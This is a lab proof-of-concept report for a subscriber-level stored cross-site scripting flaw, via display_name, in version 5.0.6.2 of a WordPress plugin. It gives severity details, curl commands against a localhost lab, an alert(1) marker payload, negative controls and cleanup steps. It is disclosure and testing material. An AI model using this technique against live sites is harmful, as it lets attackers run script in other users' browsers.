# PoC — Subscriber+ Stored XSS via display_name in breadcrumbs

- Plugin: Example Plugin 5.0.6.2 (slug: `example-plugin`)
- Attacker role: subscriber
- CVSS: 6.1 (`CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N`)
- Lab: http://127.0.0.1:8080 (lab-only — NEVER run against a live site)

## Information

| Field | Value |
| --- | --- |
| Plugin | Example Plugin (slug: `example-plugin`) |
| Version tested | 5.0.6.2 |
| Bug type | Cross-Site Scripting (XSS) |
| Severity | Medium |
| CVSS | 6.1 (Medium) (`CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N`) |
| Attacker role | subscriber |
| VDP / mVDP | VDP: not indicated; mVDP: no |
| Affected versions | < 5.0.7 (fixed in 5.0.7; tested version 5.0.6.2) |

## Prerequisites

- Lab WordPress running (`wp-audit lab up`).
- Dummy account for the attacker role created (`lab.py ensure_user`).
- Needed fixtures created (`ensure_fixtures`).

## Steps (one curl per command, one at a time)

1. `curl -s -b cookies-labsub.txt 'http://127.0.0.1:8080/wp-login.php' -d 'log=labsub&pwd=labsub-pass'`
   Sends POST /wp-login.php as subscriber using the subscriber session cookie; observe the response before continuing.
2. `curl -s -b cookies-labsub.txt 'http://127.0.0.1:8080/?author=5'`
   Sends GET /?author=5 as subscriber using the subscriber session cookie; observe: HTTP 200 + raw <script>alert(1)</script> marker in the body

## Expected result

HTTP 200 + raw <script>alert(1)</script> marker in the body

## Negative controls (must run)

- Clean control: the same request with clean input does not trigger impact.
- Role control: a lower role / logged-out user gets 401/403.
- Positive control: admin can do the same action via the official path (proves the fixtures are not broken).

## Cleanup

Restore all fixtures to their original state (delete test data, restore display_name/content, delete dummy accounts if needed).
